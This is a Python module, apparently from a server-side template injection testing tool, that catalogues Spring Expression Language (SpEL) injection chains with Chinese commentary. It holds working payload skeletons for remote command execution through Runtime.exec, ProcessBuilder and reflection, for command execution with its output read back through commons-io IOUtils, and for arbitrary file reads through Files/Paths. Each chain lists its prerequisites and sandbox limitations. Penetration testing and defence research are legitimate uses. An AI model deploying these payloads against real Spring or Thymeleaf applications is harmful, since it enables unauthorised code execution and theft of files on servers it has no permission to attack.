"""Spring EL (SpEL) object-chain skeletons."""

from __future__ import annotations

from .base import chain

CHAINS = (
    chain(
        id="spel-type-runtime",
        engine="spel",
        name="SpEL T()→Runtime",
        category="rce",
        chain_skeleton="${T(java.lang.Runtime).getRuntime().exec('{CMD}')}",
        entry_object="T(java.lang.Runtime)",
        steps=(
            "用 T() 引用 java.lang.Runtime 类型",
            "getRuntime() 取得 Runtime 实例",
            "调用 exec('{CMD}')",
        ),
        engine_version="SpEL 通用（Spring 4/5/6）；也常见于 Thymeleaf 的 ${...}",
        prerequisites=("表达式上下文允许 T() 类型引用", "MethodInvoker 允许调用 exec", "无受限 SimpleEvaluationContext"),
        limitations="SimpleEvaluationContext 可禁止类型引用、构造器和方法调用；Spring 版本与安全策略会影响 T()/exec 可达性。",
        placeholder_names=("CMD",),
        risk_note="SpEL 通用链，但 T() 与 exec 常被表达式沙箱/SimpleEvaluationContext 限制。",
    ),
    chain(
        id="spel-processbuilder",
        engine="spel",
        name="SpEL T()→ProcessBuilder",
        category="rce",
        chain_skeleton="${T(java.lang.ProcessBuilder).newInstance({ARGS}).start()}",
        entry_object="T(java.lang.ProcessBuilder)",
        steps=(
            "用 T() 引用 ProcessBuilder",
            "以 {ARGS} 作为构造参数占位",
            "start() 启动进程（实际参数需按目标环境替换）",
        ),
        engine_version="SpEL 通用",
        prerequisites=("允许 T() 与构造器调用", "{ARGS} 为符合 ProcessBuilder 构造器的参数表达式"),
        limitations="构造器签名错误会直接报错；受限 SimpleEvaluationContext 不允许 new/构造器。",
        placeholder_names=("ARGS",),
        risk_note="ProcessBuilder 链；参数占位需手工替换为 List/String[] 形式，不保证签名匹配。",
    ),
    chain(
        id="spel-reflection-runtime",
        engine="spel",
        name="SpEL 反射→Runtime",
        category="rce",
        chain_skeleton="${#this.getClass().forName('java.lang.Runtime').getMethod('exec',T(String[])).invoke(T(java.lang.Runtime).getRuntime(),new String[]{'{CMD}'})}",
        entry_object="#this（当前表达式根对象）",
        steps=(
            "用 #this.getClass().forName 取得 Runtime 类型",
            "getMethod('exec', T(String[])) 定位方法",
            "invoke(Runtime.getRuntime(), new String[]{'{CMD}'})",
        ),
        engine_version="SpEL 通用；T()、反射与 MethodInvoker 可用时",
        prerequisites=("允许类引用与反射调用", "允许 getMethod/invoke", "ClassLoader 可见 java.lang.Runtime"),
        limitations="反射同样受 SimpleEvaluationContext 与版本限制；部分安全配置禁用 getClass/forName/invoke。",
        placeholder_names=("CMD",),
        risk_note="T() 被限制时的反射替代思路；若反射/方法调用亦被禁则不适用。",
    ),
    chain(
        id="spel-ioUtils",
        engine="spel",
        name="SpEL IOUtils 读取输出",
        category="rce",
        chain_skeleton="${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('{CMD}').getInputStream())}",
        entry_object="T(java.lang.Runtime) + commons-io IOUtils",
        steps=(
            "执行 Runtime.exec('{CMD}') 取 Process",
            "getInputStream() 交给 IOUtils.toString 读取",
            "结果作为模板输出观察",
        ),
        engine_version="SpEL 通用；需 commons-io 在 classpath",
        prerequisites=("commons-io 在 classpath", "T() 与 IOUtils 方法可调用", "Runtime.exec 未被限制"),
        limitations="依赖第三方库版本/包名（org.apache.commons.io.IOUtils）；无 commons-io 时类解析失败。",
        placeholder_names=("CMD",),
        risk_note="输出读取依赖 commons-io；不同版本 IOUtils API 可能有差异。",
    ),
    chain(
        id="spel-file-read",
        engine="spel",
        name="SpEL Files/Paths 文件读取占位",
        category="file_read",
        chain_skeleton="${T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('{FILE}'))}",
        entry_object="T(java.nio.file.Files)",
        steps=(
            "用 T() 引用 Files 与 Paths",
            "Paths.get('{FILE}') 构造路径占位",
            "Files.readAllLines 读取文本行",
        ),
        engine_version="SpEL 通用（Java 8+）",
        prerequisites=("T() 与 NIO 类可引用", "进程权限允许读取 {FILE}"),
        limitations="受 Java 版本、文件权限、路径与 SecurityManager 限制；readAllLines 需字符集默认值合适。",
        placeholder_names=("FILE",),
        risk_note="文件读取仅骨架；{FILE} 须由用户在授权环境替换。",
    ),
)

__all__ = ["CHAINS"]
